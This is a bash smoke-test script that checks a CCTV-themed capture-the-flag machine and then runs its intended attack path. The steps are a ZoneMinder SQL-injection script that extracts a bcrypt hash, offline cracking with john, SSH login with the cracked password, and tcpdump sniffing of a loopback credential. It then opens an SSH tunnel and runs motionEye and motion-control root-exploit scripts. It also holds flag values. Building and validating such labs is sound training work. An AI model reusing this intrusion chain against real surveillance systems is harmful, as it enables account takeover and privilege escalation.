#!/usr/bin/env bash
set -euo pipefail
umask 077

CONTAINER="${CCTV_CONTAINER:-cctv}"
BASE_URL="${CCTV_BASE_URL:-http://127.0.0.1:18080}"
SSH_ARGS=(-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PreferredAuthentications=password -o PubkeyAuthentication=no -o ConnectTimeout=5 -p 12222)
TUNNEL_PID=""

curl -fsS -o /tmp/cctv-home.html "$BASE_URL/"
grep -q "SecureVision" /tmp/cctv-home.html
grep -q "Protection You Can Trust" /tmp/cctv-home.html
grep -q "Professional CCTV Installation and Security Services" /tmp/cctv-home.html
grep -q "Our Happy Customers" /tmp/cctv-home.html
grep -q "Staff Login" /tmp/cctv-home.html
grep -q 'href="/zm/"' /tmp/cctv-home.html
grep -q 'id="services"' /tmp/cctv-home.html
grep -q 'id="about"' /tmp/cctv-home.html
grep -q 'id="projects"' /tmp/cctv-home.html
grep -q 'id="faq"' /tmp/cctv-home.html
grep -q 'id="contact"' /tmp/cctv-home.html
if grep -qi "eyefortress" /tmp/cctv-home.html; then echo "Original company branding remains" >&2; exit 1; fi
curl -fsS "$BASE_URL/css/style.css" -o /tmp/cctv-site-style.css
grep -q "#FFD337" /tmp/cctv-site-style.css
curl -fsS "$BASE_URL/css/colors/scheme-01.css" -o /tmp/cctv-site-theme.css
grep -q "#FFD337" /tmp/cctv-site-theme.css
curl -fsS "$BASE_URL/js/designesia.js" -o /tmp/cctv-site-js.js
grep -q "header_sticky" /tmp/cctv-site-js.js
curl -fsS "$BASE_URL/images/slider/1.webp" -o /tmp/cctv-site-hero.webp
test -s /tmp/cctv-site-hero.webp
curl -fsS "$BASE_URL/fonts/fontawesome6/webfonts/fa-solid-900.woff2" -o /tmp/cctv-site-icons.woff2
test -s /tmp/cctv-site-icons.woff2
zm_status="$(curl -sS -o /tmp/cctv-zm.html -w '%{http_code}' "$BASE_URL/zm/")"
case "$zm_status" in 200|302) ;; *) echo "Unexpected ZoneMinder status: $zm_status" >&2; exit 1 ;; esac
curl -fsSL "$BASE_URL/zm/" -o /tmp/cctv-zm.html
grep -qi "ZoneMinder" /tmp/cctv-zm.html

docker exec "$CONTAINER" curl -fsS -o /tmp/cctv-motioneye.html http://127.0.0.1:8765/
docker exec "$CONTAINER" grep -qi "motionEye" /tmp/cctv-motioneye.html
docker exec "$CONTAINER" curl -fsS -o /tmp/cctv-motion-control.txt http://127.0.0.1:7999/
docker exec "$CONTAINER" grep -q "Motion 4.7.1 Running" /tmp/cctv-motion-control.txt
test "$(docker exec "$CONTAINER" curl -sS -o /dev/null -w '%{http_code}' http://127.0.0.1:8888/)" = "404"
docker exec "$CONTAINER" ffprobe -v error -rtsp_transport tcp -show_entries stream=codec_name -of csv=p=0 rtsp://127.0.0.1:8554/cctv > /tmp/cctv-rtsp-codec.txt
test -s /tmp/cctv-rtsp-codec.txt
docker exec "$CONTAINER" curl -fsS "http://127.0.0.1:7999/1/config/set?log_level=9" > /tmp/cctv-motion-log-level.txt
docker exec "$CONTAINER" timeout 15 ffmpeg -hide_banner -loglevel error -rtsp_transport tcp -i rtsp://127.0.0.1:8554/cctv -frames:v 1 -y /tmp/cctv-rtsp-frame.jpg
docker exec "$CONTAINER" test -s /tmp/cctv-rtsp-frame.jpg
docker exec "$CONTAINER" timeout 15 ffmpeg -hide_banner -loglevel error -f mpjpeg -i http://127.0.0.1:9081/ -frames:v 1 -y /tmp/cctv-motion-frame.jpg
docker exec "$CONTAINER" test -s /tmp/cctv-motion-frame.jpg

test "$(docker exec "$CONTAINER" mysql --protocol=socket -uroot -N -e "SELECT COUNT(*) FROM zm.Users WHERE Username IN ('admin','mark','superadmin')")" = "3"
test "$(docker exec "$CONTAINER" mysql --protocol=socket -uroot -N -e "SELECT COUNT(*) FROM zm.Monitors WHERE Name='CAM 01'")" = "1"
test "$(docker exec "$CONTAINER" mysql --protocol=socket -uroot -N -e "SELECT COUNT(*) FROM zm.Events WHERE Archived=1 AND Name='Archived maintenance review'")" = "1"
test "$(docker exec "$CONTAINER" mysql --protocol=socket -uroot -N -e "SELECT COUNT(*) FROM zm.Event_Data WHERE EventId=999999 AND MonitorId=1 AND FrameId=1 AND Data='TTP{cctv_web_monitor_notes_8e4d6f2a}'")" = "1"
test "$(docker exec "$CONTAINER" mysql --protocol=socket -uroot -N -e "SELECT COUNT(*) FROM zm.Events WHERE Id=999999")" = "0"
test "$(docker exec "$CONTAINER" mysql --protocol=socket -uroot -N -e "SELECT SUM(APIEnabled) FROM zm.Users")" = "0"
test "$(docker exec "$CONTAINER" mysql --protocol=socket -uroot -N -e "SELECT COUNT(*) FROM zm.Tags WHERE Name='Migration Review'")" = "1"
test "$(docker exec "$CONTAINER" mysql --protocol=socket -uroot -N -e "SELECT COUNT(*) FROM zm.Events_Tags")" = "2"

test "$(docker exec "$CONTAINER" stat -c '%U:%G:%a' /opt/video/backups)" = "root:root:755"
test "$(docker exec "$CONTAINER" stat -c '%U:%G:%a' /opt/video/backups/server.log)" = "video:video-service:644"
test "$(docker exec "$CONTAINER" stat -c '%U:%G:%a' /etc/motioneye/motion.conf)" = "root:root:644"
test "$(docker exec "$CONTAINER" stat -c '%U:%G:%a' /etc/motioneye/camera-1.conf)" = "root:root:644"
docker exec "$CONTAINER" grep -q "^camera camera-1.conf$" /etc/motioneye/motion.conf
docker exec "$CONTAINER" grep -q "^webcontrol_parms 2$" /etc/motioneye/motion.conf
docker exec "$CONTAINER" grep -q "989c5a8ee87a0e9521ec81a79187d162109282f0" /etc/motioneye/motion.conf
test "$(docker exec "$CONTAINER" stat -c '%U:%G:%a' /etc/motioneye/camera-1.conf)" = "root:root:644"
docker exec --user mark "$CONTAINER" test -r /etc/motioneye/motion.conf
docker exec --user mark "$CONTAINER" test -r /etc/motioneye/camera-1.conf
docker exec --user mark "$CONTAINER" grep -q "989c5a8ee87a0e9521ec81a79187d162109282f0" /etc/motioneye/motion.conf
test "$(docker exec "$CONTAINER" stat -c '%U:%G:%a' /opt/cctv/config/supervisord.conf)" = "root:root:600"
test "$(docker exec "$CONTAINER" stat -c '%U:%G:%a' /etc/supervisor/conf.d/cctv.conf)" = "root:root:600"
docker exec --user mark "$CONTAINER" test ! -r /opt/cctv/config/supervisord.conf
docker exec --user mark "$CONTAINER" test ! -r /etc/supervisor/conf.d/cctv.conf
docker exec "$CONTAINER" id -nG www-data | tr " " "\n" | grep -qx mysql
test "$(docker exec "$CONTAINER" stat -c '%U:%G:%a' /var/run/mysqld)" = "mysql:mysql:770"
test "$(docker exec "$CONTAINER" stat -c '%U:%G:%a' /var/run/mysqld/mysqld.sock)" = "mysql:mysql:660"
docker exec "$CONTAINER" runuser -u www-data -- /usr/bin/zmpkg.pl status | grep -qx running
protocol_client_pid="$(docker exec "$CONTAINER" pgrep -u video -f '/opt/cctv/protocol_client.py' | head -n1)"
test -n "$protocol_client_pid"
docker exec --user mark "$CONTAINER" sh -c "test ! -r /proc/$protocol_client_pid/environ"
docker exec "$CONTAINER" grep -q "^on_picture_save " /etc/motioneye/camera-1.conf
docker exec "$CONTAINER" grep -q "^snapshot_filename " /etc/motioneye/camera-1.conf
test "$(docker exec "$CONTAINER" stat -c '%U:%G:%a' /home/sa_mark/user.txt)" = "sa_mark:sa_mark:600"
test "$(docker exec "$CONTAINER" stat -c '%U:%G:%a' /root/root.txt)" = "root:root:400"
test "$(docker exec "$CONTAINER" id -u mark)" = "2000"
test "$(docker exec "$CONTAINER" id -g mark)" = "2000"
test "$(docker exec "$CONTAINER" id -u sa_mark)" = "2001"
test "$(docker exec "$CONTAINER" id -g sa_mark)" = "2001"
test "$(docker exec "$CONTAINER" id -u video)" = "2005"
test "$(docker exec "$CONTAINER" id -g video)" = "2005"
docker exec "$CONTAINER" test -r /root/root.txt
docker exec --user sa_mark "$CONTAINER" test -r /home/sa_mark/user.txt
docker exec --user sa_mark "$CONTAINER" test ! -r /root/root.txt
test "$(docker exec "$CONTAINER" stat -c '%U:%G:%a' /usr/local/sbin/cctv-entrypoint)" = "root:root:700"
test "$(docker exec "$CONTAINER" stat -c '%U:%G:%a' /usr/local/sbin/cctv-mysql-runner)" = "root:root:700"
test "$(docker exec "$CONTAINER" stat -c '%U:%G:%a' /usr/local/sbin/cctv-zoneminder-runner)" = "root:root:700"
docker exec "$CONTAINER" test ! -e /opt/zoneminder
docker exec "$CONTAINER" test ! -e /opt/motioneye-src
docker exec "$CONTAINER" test ! -x /usr/bin/gcc
docker exec "$CONTAINER" test ! -x /usr/bin/g++
docker exec "$CONTAINER" test ! -x /usr/bin/cmake
docker exec "$CONTAINER" test ! -x /usr/bin/git
docker exec "$CONTAINER" test ! -x /usr/bin/pip3
docker exec "$CONTAINER" test -f /var/lib/cctv/db-initialized
docker exec "$CONTAINER" sh -c "getcap /usr/bin/tcpdump > /tmp/cctv-tcpdump-cap.txt"
docker exec "$CONTAINER" grep -q 'cap_net_raw=eip' /tmp/cctv-tcpdump-cap.txt

docker exec --user mark "$CONTAINER" test -r /opt/video/backups/server.log
docker exec --user mark "$CONTAINER" test -r /etc/motioneye/motion.conf
docker exec --user mark "$CONTAINER" test ! -r /home/sa_mark/user.txt
docker exec --user mark "$CONTAINER" test ! -r /root/root.txt
docker exec --user mark "$CONTAINER" test ! -r /opt/cctv/seed-zone-minder.sql
docker exec "$CONTAINER" sh -c "ps -eo user,args > /tmp/cctv-processes.txt"
docker exec "$CONTAINER" grep -q '^root .*meyectl startserver' /tmp/cctv-processes.txt
docker exec "$CONTAINER" pgrep -u root -x motion >/dev/null

TEST_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
ZM_TEST_PATH="/tmp/cctv-zoneminder-sqli-smoke.py"
ME_TEST_PATH="/tmp/cctv-motioneye-cve-smoke.py"
MC_TEST_PATH="/tmp/cctv-motion-control-smoke.py"
cleanup_cve_tests() {
  docker exec "$CONTAINER" rm -f "$ZM_TEST_PATH" "$ME_TEST_PATH" "$MC_TEST_PATH" >/dev/null 2>&1 || true
  docker exec "$CONTAINER" rm -rf /tmp/cctv-cve-2025-60787 /tmp/cctv-motion-control-2026 >/dev/null 2>&1 || true
  rm -f /tmp/cctv-mark.hash /tmp/cctv-mark.pot /tmp/cctv-john.log
  if [ -n "$TUNNEL_PID" ]; then kill "$TUNNEL_PID" >/dev/null 2>&1 || true; wait "$TUNNEL_PID" 2>/dev/null || true; fi
}
trap cleanup_cve_tests EXIT

docker cp "$TEST_DIR/zoneminder-sqli-smoke.py" "$CONTAINER:$ZM_TEST_PATH"
sqli_output="$(docker exec "$CONTAINER" python3 "$ZM_TEST_PATH")"
printf '%s\n' "$sqli_output"
mark_hash="$(printf '%s\n' "$sqli_output" | sed -n 's/^MARK_BCRYPT_HASH=//p' | tail -n1)"
test -n "$mark_hash"
if [[ ! "$mark_hash" =~ ^\$2y\$10\$[./A-Za-z0-9]{53}$ ]]; then
  echo "SQLi did not return a valid bcrypt cost-10 hash" >&2
  exit 1
fi

wordlist="${CCTV_ROCKYOU_WORDLIST:-}"
test -n "$wordlist" && test -s "$wordlist"
printf 'mark:%s\n' "$mark_hash" > /tmp/cctv-mark.hash
john --format=bcrypt --wordlist="$wordlist" --pot=/tmp/cctv-mark.pot /tmp/cctv-mark.hash >/tmp/cctv-john.log
mark_password="$(john --show --format=bcrypt --pot=/tmp/cctv-mark.pot /tmp/cctv-mark.hash | awk -F: 'NR == 1 { print $2 }')"
test "$mark_password" = "password1"
printf '%s\n' "$mark_password" > /tmp/cctv-mark-password
chmod 0600 /tmp/cctv-mark-password
echo "RockYou-10 offline bcrypt cracking: PASS"


# Authenticate as mark over SSH, inspect the maintenance log, and capture
# the real loopback exchange from the player's account rather than docker exec.
mark_password="$(cat /tmp/cctv-mark-password)"
maintenance_log="$(sshpass -p "$mark_password" ssh "${SSH_ARGS[@]}" mark@127.0.0.1 'cat /opt/video/backups/server.log')"
printf '%s\n' "$maintenance_log" | grep -q "Authorization as sa_mark successful"

capture_output="$(timeout 50 sshpass -p "$mark_password" ssh "${SSH_ARGS[@]}" mark@127.0.0.1 'timeout 40 tcpdump -ni lo -A -l -s0 "tcp dst port 5000" 2>/dev/null || true')"
captured_password="$(printf '%s\n' "$capture_output" | sed -n 's/.*AUTH sa_mark \([A-Za-z0-9][A-Za-z0-9]*\).*/\1/p' | head -n1)"
test -n "$captured_password"

user_flag="$(sshpass -p "$captured_password" ssh "${SSH_ARGS[@]}" sa_mark@127.0.0.1 'cat /home/sa_mark/user.txt')"
test "$user_flag" = "TTP{cctv_sa_mark_user_39a7b5c1}"
sshpass -p "$mark_password" ssh "${SSH_ARGS[@]}" mark@127.0.0.1 'test -r /opt/video/backups/server.log && test ! -r /home/sa_mark/user.txt && test ! -r /root/root.txt'
sshpass -p "$captured_password" ssh "${SSH_ARGS[@]}" sa_mark@127.0.0.1 'test -r "/home/sa_mark/SecureVision Staff Announcement.pdf" && test ! -r /root/root.txt'

# Verify the intended SSH local-forwarding route to the loopback-only motionEye UI.
sshpass -p "$mark_password" ssh "${SSH_ARGS[@]}" -o ExitOnForwardFailure=yes -N -L 18765:127.0.0.1:8765 mark@127.0.0.1 >/tmp/cctv-motioneye-tunnel.log 2>&1 &
TUNNEL_PID=$!
tunnel_ready=0
for attempt in $(seq 1 20); do
  if curl -fsS --max-time 2 http://127.0.0.1:18765/ -o /tmp/cctv-motioneye-tunnel.html; then tunnel_ready=1; break; fi
  sleep 0.5
done
test "$tunnel_ready" = "1"
grep -qi "motionEye" /tmp/cctv-motioneye-tunnel.html

docker cp "$TEST_DIR/motioneye-cve-smoke.py" "$CONTAINER:$ME_TEST_PATH"
docker exec --user mark -e CCTV_CAPTURED_PASSWORD="$captured_password" "$CONTAINER" python3 "$ME_TEST_PATH"
docker cp "$TEST_DIR/motion-control-root-smoke.py" "$CONTAINER:$MC_TEST_PATH"
docker exec --user mark "$CONTAINER" python3 "$MC_TEST_PATH"

echo "CCTV player-path smoke: Web SQLi Flag, SSH mark, live PCAP credential recovery, SSH sa_mark User Flag, SSH motionEye forwarding and Root execution: PASS"
